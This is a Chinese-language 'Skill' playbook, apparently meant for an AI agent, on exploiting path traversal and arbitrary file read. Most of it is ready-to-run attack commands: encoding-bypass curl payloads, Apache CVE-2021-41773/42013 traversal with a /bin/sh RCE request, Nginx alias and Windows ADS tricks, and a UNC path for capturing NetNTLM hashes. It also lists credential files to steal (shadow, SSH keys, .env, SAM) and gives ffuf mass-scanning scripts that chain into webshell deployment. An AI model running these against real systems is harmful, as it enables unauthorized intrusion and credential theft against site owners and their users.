---
disable-model-invocation: true
name: path-traversal-file-read
description: "路径穿越与任意文件读取：编码变形矩阵、各语言栈归一化差异、Windows ADS 与 8.3 短名、Nginx alias、Apache 穿越。 当参数含 file/path/download 等文件名语义、或静态资源可穿越时使用此 Skill。"
metadata:
  tags: "路径穿越,path traversal,任意文件读取,LFI,..%2f,alias off-by-slash,ADS,8.3短名,Apache 41773,ffuf"
  category: "exploit"
---

# 路径穿越与任意文件读取

## 核心结论

- 原理：应用把用户输入的路径片段直接拼进文件系统调用，最终路径逃出了预期根目录；成败取决于「目标运行时对路径的归一化时机」——先解码再校验，还是先校验再解码。
- 判据：必须用**文件内容指纹**证明读取成功（`root:x:0:0:`、`[extensions]`、`SELF_CONTAINED`），仅凭 200 状态码或 body 长度变化会大面积误报。
- 三类入口：文件名参数、静态资源处理器（`/static/`、`/download/`）、框架的文件视图（Spring `ResourceHttpRequestHandler`、PHP `realpath`、Node `path.join`）。

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| 参数名含 `file` / `path` / `filename` / `download` / `template` / `lang` / `page` | 高概率直接拼接 | Phase 1 单点验证 |
| 响应报错含 `FileNotFoundException`、`java.io.File`、`open_basedir`、`No such file` | 明确走文件系统，且回显路径 | Phase 2 从报错路径反推根目录 |
| 静态资源 URL 形如 `/static/app.js`、`/img/a.png` | 静态处理器可穿越 | Phase 3 打 alias / ResourceHandler |
| Nginx 配置 `location /static { alias /var/www/static/; }` 而无斜杠结尾 | off-by-slash | Phase 4 直接 `/static../` |
| Apache 版本 2.4.49 / 2.4.50，且 `/cgi-bin/` 存在 | 已知穿越 + RCE 链 | Phase 4 打 CVE-2021-41773/42013 |
| 参数值被 URL 解码一次后再拼路径 | 双重编码可能生效 | Phase 2 打 `%252f` |

## 决策树

```text
入口: 疑似文件读取点
├─ 参数值直接拼路径?
│   ├─ 回显内容 -> Phase 1 直接 ../ 验证
│   └─ 无回显 (仅布尔/时间差) -> 改盲读: 判断文件存在性差异
├─ 简单 ../ 被拦?
│   ├─ 403 且是 WAF -> Phase 2 编码变形 (%2f/%252f/%5c/%c0%ae/%u002e/全角点)
│   ├─ 404 且是源站 -> 前缀深度不足, 加 ../ 层数 (最多 12 层)
│   └─ 200 但内容为首页 -> 路径被归一化, 试绝对路径 /etc/passwd
├─ 静态资源路径?
│   ├─ Nginx alias 无尾斜杠 -> /static../ 读上层
│   ├─ Spring ResourceHandler -> /static/..%2f..%2fWEB-INF/web.xml
│   └─ Apache 2.4.49/2.4.50 -> /.%2e/.%2e/etc/passwd
└─ 要拿 RCE?
    ├─ 可读日志 + 可包含 -> 日志投毒 (lfi-rfi-methodology)
    ├─ Apache 2.4.49 且开 cgi -> mod_cgi RCE
    └─ 只读不执行 -> 收集凭据横向 (post-exploit-linux)
```

## Phase 1：单点验证与深度标定

原理：先在已知绝对路径上确认「读得到」，再用递增层数确定当前工作目录深度。层级猜错会得到 404，容易误判为「无漏洞」。

```bash
# 最基础的绝对路径与相对路径各打一次
curl -sS --path-as-is 'https://target.example/download?file=/etc/passwd' | head -3
curl -sS --path-as-is 'https://target.example/download?file=../../../../etc/passwd' | head -3

# 层数标定：2 到 10 层各一次，记录哪个返回了 root:
for n in $(seq 2 10); do
  d=$(printf '../%.0s' $(seq 1 $n))
  code=$(curl -sS -o /tmp/t.$$ -w '%{http_code}' --path-as-is "https://target.example/download?file=${d}etc/passwd")
  printf 'depth=%-2s code=%s root=%s\n' "$n" "$code" "$(grep -c '^root:' /tmp/t.$$)"
done

# 报错回显时，从异常里反推真实根目录
curl -sS 'https://target.example/download?file=AAAA' | grep -oiE '(/[a-zA-Z0-9._-]+)+/[a-zA-Z0-9._-]+' | head -5
```

判据：
- 命中 -> body 含 `root:x:0:0:root:/root:/bin/bash` 或 `daemon:x:1:1:`，且总行数大于 10。
- 未命中 -> 全部 404：层数不够或路径被前缀化。改用绝对路径 `/etc/passwd`、`/etc/hostname` 试探。
- 误报识别：body 里出现 `root:` 但来自 `/etc/passwd` 的 HTML 高亮展示页面（文件管理器功能），要看是否有 `Content-Type: text/plain` 与连续多行。

## Phase 2：编码与变形矩阵

原理：校验发生在解码前，攻击就发生在解码后。每一层解码都是一次机会，关键是对齐「目标解码了几次」。

```bash
# 一层编码
curl -sS --path-as-is 'https://target.example/download?file=..%2f..%2f..%2f..%2fetc%2fpasswd'
# 双重编码（目标解码两次，或先解码一次再交给另一个组件）
curl -sS --path-as-is 'https://target.example/download?file=..%252f..%252f..%252fetc%252fpasswd'
# 反斜杠（Windows / Java 接受 \ 作分隔符）
curl -sS --path-as-is 'https://target.example/download?file=..%5c..%5c..%5cwindows%5cwin.ini'
# 点号编码
curl -sS --path-as-is 'https://target.example/download?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd'
# UTF-8 overlong 编码的 . 与 /（老 Tomcat/JBoss 会解码）
curl -sS --path-as-is 'https://target.example/download?file=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd'
# IIS / 老 ASP 的 16 位 unicode 编码
curl -sS --path-as-is 'https://target.example/download?file=%u002e%u002e%u002f%u002e%u002e%u002fwindows/win.ini'
# 全角点（U+FF0E）与全角斜杠，部分规范化库会折叠成半角
curl -sS --path-as-is 'https://target.example/download?file=％2e％2e／etc／passwd'
# 混合：编码斜杠 + 明文点
curl -sS --path-as-is 'https://target.example/download?file=..%2F..%2F..%2Fetc%2Fpasswd'
```

编码变形对照（按生效概率排序）：

| 变形 | 原始形态 | 典型生效场景 | 说明 |
|------|----------|--------------|------|
| `../` | 明文 | 无过滤、直接拼接 | 基线，先试 |
| `..%2f` | 编码斜杠 | 只过滤 `../` 字符串的 WAF | 最常见绕过 |
| `..%252f` | 双重编码 | 容器解码一次 + 框架再解码一次 | Tomcat + 自定义过滤器 |
| `..%5c` | 编码反斜杠 | Windows 后端、Java `File` | `\` 在 Windows 是合法分隔符 |
| `%2e%2e%2f` | 编码点+斜杠 | 过滤 `..` 明文 | 等价但绕过字符串匹配 |
| `%c0%ae%c0%ae/` | UTF-8 overlong | 老 Tomcat、老 JBoss | 现代 JDK 会拦下非法 UTF-8 |
| `%u002e%u002e%u002f` | 16 位 Unicode | IIS、老 ASP.NET、部分 Java 容器 | `%u` 前缀非标准但被多语言解析 |
| `....//` | 双写 | 只做一次 `str_replace('../','')` | 删除后重新拼出 `../` |
| `..%00/` | NUL 截断 | PHP < 5.3.4、老 Java | 新版本返回 400 |
| `％2e％2e／` | 全角 | 先做 Unicode NFKC 归一化再校验 | 归一化顺序错误时生效 |
| 末尾点/空格 | `etc/passwd.` 或 `etc/passwd ` | Windows | Win32 API 自动裁剪尾部点与空格 |

判据：
- 命中 -> 任一变形返回含 `root:x:0:0:` 的 body。
- 未命中 -> 说明过滤发生在解码之后且覆盖完整，转 Phase 3 打栈特性。
- 误报识别：`%c0%ae` 在现代 JDK 上会让 Tomcat 返回 400 并记录 `Invalid character found in the request target`，这是被拦下而非绕过。

## Phase 3：不同运行时栈的行为差异

原理：每个运行时的路径归一化函数语义不同，同一 payload 在 A 栈成功、B 栈 404。按指纹选 payload 比盲目枚举快十倍。

| 栈 / 组件 | 关键行为 | 可用 payload | 判定细节 |
|-----------|----------|--------------|----------|
| Java `new File(base, userInput)` | 不做归一化，`..` 原样交给 OS | `../../etc/passwd` | `getCanonicalPath()` 才归一化，`getAbsolutePath()` 不归一化 |
| Java `Paths.get(...).normalize()` | 归一化但允许结果逃出 base | `../../etc/passwd` | 归一化后仍可越界，需 `startsWith(base)` 校验 |
| Spring `ResourceHttpRequestHandler` | 解码 `%2f` 后做 `cleanPath` | `/static/..%2f..%2fWEB-INF/web.xml` | 命中时 `Content-Type` 为 `application/xml` |
| Spring `ClassPathResource` | 允许 `..` 但在 classpath 内 | `../../application.yml` | 越出 classpath 后返回空 |
| Tomcat | 默认拦截 `%2f`（`ALLOW_ENCODED_SLASH=false`） | 改打 `%5c`、`;` 或 `..;/` | 返回 400 是容器层拦截，非应用层 |
| Tomcat `..;/` | `;` 后为 path parameter，被剥离 | `/static/..;/WEB-INF/web.xml` | 分号截断的经典手法，`%2f` 被拦时首选 |
| Node `path.join(base, input)` | **会**归一化，`..` 可逃出 base | `../../etc/passwd` | `join` 不设边界，需自行 `startsWith` |
| Node `path.resolve(base, input)` | 输入含 `/` 时忽略 base | `/etc/passwd` | 绝对路径直接生效，最危险 |
| Node `express.static` | 内部用 `send`，拦下 `..` | 需 `%2e%2e%2f` 或编码绕 | 新版 `send` 会 403 |
| PHP `realpath()` | 解析符号链接与 `..`，返回 false 时绕过 | 用 `php://filter` 或日志文件 | `realpath` 失败常被当成「继续执行」 |
| PHP `str_replace('../','')` | 单次替换 | `....//` → `../` | 双写必试 |
| PHP `basename()` | 只取最后一段 | `....//etc/passwd` 被切成 `passwd` | 此时改打 `php://filter` |
| Python `os.path.join` | 绝对路径覆盖前缀 | `/etc/passwd` | 与 Node `resolve` 同病 |
| Python `os.path.normpath` | 归一化但保留越界 | `../../etc/passwd` | 需 `os.path.commonpath` 校验 |

```bash
# Spring 静态资源处理器穿越（读 WEB-INF 下的配置）
curl -sS --path-as-is 'https://target.example/static/..%2f..%2fWEB-INF/web.xml' | head -20
curl -sS --path-as-is 'https://target.example/static/..%2f..%2fWEB-INF/classes/application.yml'

# Tomcat 分号绕过（%2f 被拒时）
curl -sS --path-as-is 'https://target.example/static/..;/WEB-INF/web.xml'

# PHP filter 链读取源码（绕过 basename 与 realpath 失败）
curl -sS --path-as-is 'https://target.example/index.php?page=php://filter/convert.base64-encode/resource=config.php' | base64 -d

# Node/Express：绝对路径直接覆盖 base
curl -sS --path-as-is 'https://target.example/api/file?name=/etc/passwd'
```

判据：
- 命中 -> `web.xml` 返回 `<web-app`；`application.yml` 返回 `spring:` 或 `datasource:`。
- 未命中 -> Tomcat 返回 400 说明是容器拦截，改 `;` 变体或 `%5c`；Spring 返回 404 说明路径映射未覆盖，改 `/actuator/` 或其他静态前缀。
- 误报识别：`web.xml` 返回 200 但 body 是 XML 解析错误页，说明读到了但被解析器处理，改读 `.properties` 这类非解析文件。

## Phase 4：Windows 特性与中间件已知面

原理：Windows 有 ADS、8.3 短名、UNC、尾部点/空格裁剪四套额外的文件名解析规则；Nginx/Apache 有独立的配置级缺陷。这三块是 Linux 常规思路的盲区。

```bash
# ADS 数据流：同一文件的未命名流，可绕过「必须存在该文件」的校验
curl -sS --path-as-is 'https://target.example/download?file=web.config::$DATA'
curl -sS --path-as-is 'https://target.example/download?file=index.aspx::$DATA'

# 8.3 短名：长目录名可被短名替代，绕过只匹配长名的黑名单
curl -sS --path-as-is 'https://target.example/download?file=C:%5cPROGRA~1%5cconfig.ini'
curl -sS --path-as-is 'https://target.example/download?file=C:%5cWindows%5cwin.ini'
curl -sS --path-as-is 'https://target.example/download?file=..%5c..%5c..%5cWindows%5cSystem32%5cdrivers%5cetc%5chosts'

# 尾部点与空格：Win32 自动裁剪，可用于绕过扩展名后缀校验
curl -sS --path-as-is 'https://target.example/download?file=..%5cweb.config.'
curl -sS --path-as-is 'https://target.example/download?file=..%5cweb.config%20'

# UNC 路径：强制走 SMB，可配合 Responder 抓 NetNTLM（内网场景）
curl -sS --path-as-is 'https://target.example/download?file=%5c%5c10.10.10.5%5cshare%5cx.txt'
```

```bash
# Nginx alias off-by-slash：location 无尾斜杠时，/static../ 等价于 root 的上级目录
curl -sS --path-as-is 'https://target.example/static../etc/passwd'
curl -sS --path-as-is 'https://target.example/static../app/config.php'
# 对应错误配置
# location /static { alias /var/www/app/static/; }
# 正确写法: location /static/ { alias /var/www/app/static/; }
```

```bash
# Apache 2.4.49 路径穿越（CVE-2021-41773）
curl -sS --path-as-is 'http://target.example/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd'
# Apache 2.4.50（CVE-2021-42013）：双重编码绕过 2.4.49 的补丁
curl -sS --path-as-is 'http://target.example/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd'
# 同漏洞的 RCE 前置：确认 mod_cgi 开启后可执行 /bin/sh
curl -sS --path-as-is -X POST 'http://target.example/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh' \
  --data 'echo Content-Type: text/plain; echo; id'
```

判据：
- 命中 -> `win.ini` 含 `[extensions]` 与 `[fonts]`；`::$DATA` 返回原始文件而非 404；`/static../etc/passwd` 返回 `root:x:0:0:`。
- 未命中 -> Apache 返回 403 说明 `Require all denied` 生效（2.4.49 默认配置下 `/` 是 denied，只有 `cgi-bin` 放开）；返回 404 说明版本已修补。
- 误报识别：`/static../etc/passwd` 返回 400 是 Nginx 自身拦截畸形路径，与 off-by-slash 存在与否无关，要看 `alias` 是否真的缺尾斜杠。

## 高价值目标文件清单

| 平台 | 路径 | 提取价值 | 内容指纹 |
|------|------|----------|----------|
| Linux | `/etc/passwd` | 用户名、shell、家目录 | `root:x:0:0:` |
| Linux | `/etc/shadow` | 密码哈希（需 root） | `root:$6$` 或 `root:$y$` |
| Linux | `/proc/self/environ` | 环境变量里的 DB 密码、API key | `PATH=` 与 `\0` 分隔 |
| Linux | `/proc/self/cmdline` | 启动命令、jar 路径、配置文件位置 | `-jar`、`-Dspring` |
| Linux | `~/.ssh/id_rsa` | 私钥，直接横向 | `-----BEGIN OPENSSH PRIVATE KEY-----` |
| Windows | `C:\Windows\win.ini` | 存在性验证 | `[extensions]` |
| Windows | `web.config` / `*.config` | 连接字符串、machineKey | `<connectionStrings>` |
| Windows | `C:\Windows\Panther\Unattend.xml` | 部署期明文管理员密码 | `<Password>` + `<Value>` |
| Windows | `C:\Windows\System32\config\SAM` | 哈希（通常被锁，读备份） | `regf` 魔数 |
| Java | `WEB-INF/web.xml` | 路由、过滤器、安全约束 | `<web-app` |
| Java | `WEB-INF/classes/application.yml` | 数据源、redis、密钥 | `spring:` / `datasource:` |
| Java | `WEB-INF/classes/*.properties` | 同上，老项目主力 | `jdbc:` / `password=` |
| Java | `WEB-INF/classes/*.jks` / `*.p12`（keystore） | 签名/加密密钥（二进制） | 文件头 `\xfe\xed\xfe\xed` |
| 通用 | `.env` | 全部服务的凭据 | `DB_PASSWORD=` |

## Phase 5：批量探测与判据自动化

原理：单点手工试完就进入批量阶段。用 ffuf 把「路径字典」喂进参数位，用 `-mr` 做内容匹配而不是状态码匹配——这是把误报压到最低的关键。

```bash
# 1. 准备字典：常见 Linux/Windows 敏感文件路径
cat > /tmp/trav.txt <<'EOF'
../../../../etc/passwd
..%2f..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252f..%252fetc%252fpasswd
....//....//....//....//etc/passwd
/etc/passwd
..%5c..%5c..%5c..%5cwindows%5cwin.ini
../../../../windows/win.ini
..%2f..%2f..%2f..%2fproc%2fself%2fenviron
..%2f..%2f..%2f..%2fWEB-INF%2fweb.xml
EOF

# 2. ffuf 打参数位，用 -mr 匹配 passwd 的内容特征（比 -mc 200 精准得多）
ffuf -u 'https://target.example/download?file=FUZZ' -w /tmp/trav.txt \
  -mr 'root:x:0:0' -t 10 -timeout 8 -H 'User-Agent: Mozilla/5.0' -v

# 3. 换 win.ini 特征再扫一轮，覆盖 Windows 目标
ffuf -u 'https://target.example/download?file=FUZZ' -w /tmp/trav.txt \
  -mr '\[extensions\]' -t 10 -timeout 8

# 4. 静态资源前缀批量（不需要参数，直接把 payload 拼在路径里）
ffuf -u 'https://target.example/static/FUZZ' -w /tmp/trav.txt \
  -mr 'root:x:0:0' -t 10 -timeout 8

# 5. 用 -fr 过滤「返回首页」的假命中（首页通常含固定标题）
ffuf -u 'https://target.example/download?file=FUZZ' -w /tmp/trav.txt \
  -mr 'root:x:0:0' -fr 'Welcome to|404 Not Found|<title>Home' -t 10

# 6. 无 ffuf 环境的等价写法：按内容判定并落盘证据
BASE='https://target.example/download?file='
while read -r p; do
  curl -sS --path-as-is --max-time 8 "${BASE}${p}" | grep -q 'root:x:0:0' && echo "[HIT] $p"
done < /tmp/trav.txt
```

判据：
- 命中 -> `-mr` 匹配到 `root:x:0:0`（Linux）或 `[extensions]`（Windows），且 `-fr` 没有把它当首页过滤掉。
- 未命中 -> 换字典（加 `%00`、`;`、大小写变体），或换参数名（同一路径多个参数逐个试）。
- 误报识别：`-mc 200` 在带通配符路由的应用上会全部命中；`-fs` 按 size 过滤时压缩差异会导致漏报，统一加 `-H 'Accept-Encoding: identity'`。

## 载荷速查

| 场景 | 载荷 | 说明 |
|------|------|------|
| 基线 | `../../../../etc/passwd` | 深度从 4 开始，不够再加 |
| 单层编码 | `..%2f..%2f..%2fetc%2fpasswd` | 绕过 `../` 字符串黑名单 |
| 双重编码 | `..%252f..%252f..%252fetc%252fpasswd` | 容器 + 框架各解码一次 |
| 反斜杠 | `..%5c..%5cwindows%5cwin.ini` | Windows / Java |
| UTF-8 overlong | `%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd` | 老 Tomcat/JBoss |
| 16 位 Unicode | `%u002e%u002e%u002fetc%u002fpasswd` | IIS / 老 ASP.NET |
| 绝对路径覆盖 | `/etc/passwd` | Node `path.resolve`、Python `os.path.join` |
| Spring 静态 | `/static/..%2f..%2fWEB-INF/web.xml` | ResourceHttpRequestHandler |
| Tomcat 分号 | `/static/..;/WEB-INF/web.xml` | `%2f` 被容器拦截时 |
| Nginx alias | `/static../etc/passwd` | `alias` 缺尾斜杠 |
| Apache 2.4.49 | `/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd` | CVE-2021-41773 |
| Apache 2.4.50 | `/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/etc/passwd` | CVE-2021-42013 |
| Windows ADS | `web.config::$DATA` | 绕过存在性校验 |
| 尾部裁剪 | `..\web.config.` / `..\web.config%20` | Win32 自动去尾点/空格 |
| UNC | `\\10.10.10.5\share\x.txt` | 触发 SMB 认证，配合 Responder |

## 常见坑与误判

- **只用 200 判定**：SPA 的 catch-all 路由对任何路径都返回 200 首页，`-mc 200` 会 100% 假阳性。一律用 `-mr` 匹配文件内容特征。
- **`--path-as-is` 必须加**：curl 默认会把 `../` 归一化成 `/`，导致 payload 在客户端就被吃掉，服务端根本没收到穿越意图。这是最高频的自伤。
- **CDN 先规范化**：Cloudflare 默认把 `%2f`、`..` 规范化或直接 400，穿透 CDN 打源站 IP 才能看到真实行为，必要时配合 `cdn-origin-ip-discovery` 找源站。
- **WAF 拦 `../` 的返回码是 403 而非 404**：两者含义完全不同。403 说明字符被规则命中（换编码继续），404 说明源站真的没这个路径（加深度）。
- **路径深度猜错就 404**：应用 CWD 可能在 `/opt/app/bin`，4 层不够。用固定 8 层起步，或直接用绝对路径。
- **`%2f` 在 Tomcat 默认返回 400**：这是容器级 `ALLOW_ENCODED_SLASH=false` 的保护，不是应用层过滤；此时改打 `%5c` 或 `..;/`。
- **压缩改变 body 长度**：用 `-fs` 按大小过滤时，gzip 会让同一页面长度波动。统一 `-H 'Accept-Encoding: identity'`。
- **`realpath()` 失败会静默继续**：PHP 里 `realpath` 返回 false 后很多代码继续拼接原字符串，看起来「校验通过」其实是漏洞入口。
- **读不到 `/etc/shadow` 是权限而非漏洞不存在**：用 `/etc/passwd` 定型后再判断能否提权读 shadow。
- **Windows 的 `%00` 通常返回 400**：现代 IIS/ASP.NET 已修复 NUL 截断，别在 Windows 目标上死磕 `%00`，改打 `::$DATA` 与尾部点。
- **日志文件路径随发行版变化**：`/var/log/nginx/access.log`、`/var/log/apache2/access.log`、`/usr/local/nginx/logs/` 都要试，日志投毒前必须确认路径可读且可写。

## 与其他 Skill 的衔接

- 前置：`recon-full`（确认中间件与版本）、`dirsearch-fuzz` 或 `ffuf-fuzz`（找入口参数）、`information-disclosure-methodology`（先拿源码再定点打）。
- 并行：`lfi-rfi-methodology`（读到文件后要执行代码）、`web-cache-deception`（静态资源处理器同源问题）、`cdn-origin-ip-discovery`（CDN 规范化绕过）。
- 后续：读到 `application.yml` / `.env` 后接 `cloud-aksk-exploit` 或 `database-tactics`；读到私钥接 `ssh-pentesting`；拿到 shell 接 `post-exploit-linux` / `post-exploit-windows`；日志投毒接 `webshell-deploy`。
- 报告：`report-generate`（任意文件读取的危害定级）。

## 参考

- OWASP WSTG：Path Traversal 测试项（WSTG-ATHZ-01）。
- Apache HTTP Server 2.4.49 / 2.4.50 路径穿越与 RCE 公告（CVE-2021-41773、CVE-2021-42013），修复版本 2.4.51。
- Nginx `alias` 与 `location` 尾斜杠语义差异（官方文档 `ngx_http_core_module` 的 `alias` 一节）；Microsoft 文档：文件名、路径与命名空间（ADS、8.3 短名、尾部点与空格裁剪规则）。
